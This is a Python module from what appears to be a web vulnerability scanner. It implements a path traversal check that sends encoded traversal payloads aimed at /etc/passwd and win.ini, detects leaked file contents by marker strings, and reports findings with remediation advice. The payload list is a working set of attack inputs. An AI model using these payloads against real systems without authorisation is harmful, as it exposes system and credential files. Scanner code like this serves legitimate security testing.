from ..models import Finding
from .common import send, snippet

CHECK = "Path Traversal"

REMEDIATION = (
    "Resolve the requested path against a fixed base directory, reject any value that escapes it after "
    "normalisation, and never build a filesystem path from raw user input."
)

PAYLOADS = [
    "../../../../etc/passwd",
    "../../../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2fetc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd",
    "..%252f..%252f..%252f..%252fetc/passwd",
    "..%c0%af..%c0%af..%c0%af..%c0%afetc/passwd",
    "/etc/passwd",
    "..\\..\\..\\..\\windows\\win.ini",
    "..%5c..%5c..%5c..%5cwindows%5cwin.ini",
]

MARKERS = [
    ("root:x:0:0:", "the Linux password file"),
    ("[extensions]", "the Windows win.ini file"),
]

INTERESTING = ("file", "path", "page", "doc", "document", "template", "include", "view", "load", "read", "download", "img", "image", "src", "folder", "dir")


def _interesting(point):
    name = point.param.lower()
    if any(word in name for word in INTERESTING):
        return True
    value = str(point.params.get(point.param, "")).strip()
    return value.startswith(("/", "./", "../", "\\")) or "." in value.split("/")[-1]


def run(point, session, context):
    if not _interesting(point):
        return []
    context.count(CHECK, checks=1)
    for payload in PAYLOADS:
        context.count(CHECK, payloads=1)
        response, body, _, error = send(session, point, payload)
        if response is None or error:
            continue
        matched = ""
        label = ""
        for marker, description in MARKERS:
            if marker in body:
                matched = marker
                label = description
                break
        if not matched:
            continue
        if matched in (context.baseline_body or ""):
            continue
        context.count(CHECK, payloads=1)
        confirm, confirm_body, _, confirm_error = send(session, point, payload)
        if confirm is None or confirm_error or matched not in confirm_body:
            continue
        return [
            Finding(
                check=CHECK,
                title="Path traversal",
                severity="High",
                url=point.url,
                method=point.method,
                parameter=point.param,
                description=(
                    f"The parameter is used to build a file path, and the payload below returns the contents of {label}. "
                    "The traversal escapes the intended directory and is reproducible."
                ),
                payload=payload,
                evidence=f"marker {matched} returned twice | response: {snippet(body, matched)}",
                remediation=REMEDIATION,
                confidence="high",
            )
        ]
    return []
